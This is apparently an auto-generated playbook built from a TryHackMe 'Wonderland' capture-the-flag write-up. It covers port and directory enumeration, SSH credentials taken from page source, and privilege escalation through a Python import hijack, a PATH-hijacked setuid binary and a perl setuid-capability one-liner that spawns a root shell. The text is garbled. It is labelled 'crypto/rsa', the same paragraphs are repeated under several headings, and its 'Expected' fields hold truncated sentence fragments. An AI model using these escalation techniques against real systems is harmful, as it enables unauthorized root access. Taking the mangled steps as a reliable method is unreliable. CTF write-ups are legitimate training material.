# Enumeration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-60F7C4FB3BCCD209`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/Wonderland/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Wonderland/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt Seeing that we have to "follow the rabbithole" on the website and the first directory is just /r, I guessed that I have to go to /r/a/b/b/i/t If we look at the source of this, we find: alice:HowDothTheLittleCrocodileImproveHisShiningTail This looks like it works as ssh credentials

## Concept

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt Seeing that we have to "follow the rabbithole" on the website and the first directory is just /r, I guessed that I have to go to /r/a/b/b/i/t If we look at the source of this, we find: alice:HowDothTheLittleCrocodileImproveHisShiningTail This looks like it works as ssh credentials

## Objective

Reproduce the documented solution for Enumeration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- gobuster
- privesc to rabbit
- privesc to rabbit (command 2)

## Tools

nmap, gobuster, wget, python, file, ghidra

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -oN init.nmap

**Expected:** Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-22 15:27 EST
Nmap scan report for {target_ip}
Host is up (0.14s latency).
Not shown: 998 closed ports
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 8e:ee:fb:96:ce:ad:70:dd:05:a9:3b:0d:b0:71:b8:63 (RSA)
|   256 7a:92:79:44:16:4f:20:43:50:a9:a8:47:e2:c2:be:84 (ECDSA)
|_  256 00:0b:80:44:e6:3d:4b:69:47:92:2c:55:14:7e:2a:c9 (ED25519)
80/tcp open  http    Golang net/http server (Go-IPFS json-rpc or InfluxDB API)
|_http-title: Follow the white rabbit.
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 42.37 seconds

### analysis: gobuster

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt Seeing that we have to "follow the rabbithole" on the website and the first directory is just /r, I guessed that I have to go to /r/a/b/b/i/t If we look at the source of this, we find: alice:HowDothTheLittleCrocodileImproveHisShiningTail This looks like it works as ssh credentials

**Expected:** ===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}/
[+] Threads:        10
[+] Wordlist:       /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Timeout:        10s
===============================================================
2021/02/22 15:50:18 Starting gobuster
===============================================================
/img (Status: 301)
/r (Status: 301)
Progress: 12164 / 220561 (5.52%)
===============================================================
2021/02/22 15:52:34 Finished
===============================================================

### privilege_escalation: privesc to rabbit

Running sudo -l gives us the following output: Looking at the file, we can see that it does import random.py at the start We can overload that import by creating our own file that does something malicious To get a shell, we can make a file random.py with the following contents: Running sudo -u rabbit /usr/bin/python3.6 /home/alice/walrus_and_the_carpenter.py gets us to the rabbit user

Documented artifact:
Matching Defaults entries for alice on wonderland:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User alice may run the following commands on wonderland:
    (rabbit) /usr/bin/python3.6 /home/alice/walrus_and_the_carpenter.py

**Expected:** gives us the following output: Looking at the file, we can see that it does import random.

### privilege_escalation: privesc to rabbit (command 2)

Running sudo -l gives us the following output: Looking at the file, we can see that it does import random.py at the start We can overload that import by creating our own file that does something malicious To get a shell, we can make a file random.py with the following contents: Running sudo -u rabbit /usr/bin/python3.6 /home/alice/walrus_and_the_carpenter.py gets us to the rabbit user

```python
import os

os.system("/bin/sh")
```

**Expected:** gives us the following output: Looking at the file, we can see that it does import random.

### privilege_escalation: privesc to hatter

In the rabbit home directory, there is a binary called teaParty We don't really know what it does, so let's run it locally First, start a file server on the machine with python3 -m http.server Then do wget {target_ip}:8000/teaParty to get the binary locally Looking at the disascompilation in ghidra shows us the following for main (which was the only user-defined-function): These ensure that privileges don't drop during the program Running id hatter shows us that id 1003, (aka the 0x3eb in the

```c
void main(void)

{
  setuid(0x3eb);
  setgid(0x3eb);
  puts("Welcome to the tea party!\nThe Mad Hatter will be here soon.");
  system("/bin/echo -n \'Probably by \' && date --date=\'next hour\' -R");
  puts("Ask very nicely, and I will give you some tea while you wait for him");
  getchar();
  puts("Segmentation fault (core dumped)");
  return;
}
```

**Expected:** uid=1003(hatter) gid=1003(hatter) groups=1003(hatter)

### privilege_escalation: privesc to hatter (command 2)

In the rabbit home directory, there is a binary called teaParty We don't really know what it does, so let's run it locally First, start a file server on the machine with python3 -m http.server Then do wget {target_ip}:8000/teaParty to get the binary locally Looking at the disascompilation in ghidra shows us the following for main (which was the only user-defined-function): These ensure that privileges don't drop during the program Running id hatter shows us that id 1003, (aka the 0x3eb in the

```bash
#!/bin/sh
/bin/sh
```

**Expected:** uid=1003(hatter) gid=1003(hatter) groups=1003(hatter)

### privilege_escalation: privesc to root

Let's upload linpeas We can set up a file server with python3 -m http.server 80 My tun0 address is {target_ip} Run wget {target_ip}/linpeas.sh Running linpeas, there's a lot of output, but we see some interesting setuid binaries: perl is an easy way to privesc, so we can run ./perl -e 'use POSIX (setuid); POSIX::setuid(0); exec "/bin/bash";' Reference Now, running cat /root/user.txt, we get the user flag: <REDACTED_FLAG> Running cat /alice/root.txt gets the root flag: <REDACTED_FLAG>

Documented artifact:
Files with capabilities:
/usr/bin/perl5.26.1 = cap_setuid+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/bin/perl = cap_setuid+ep

**Expected:** output, but we see some interesting setuid binaries: perl is an easy way to privesc, so we can run .

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/Wonderland/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Wonderland/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
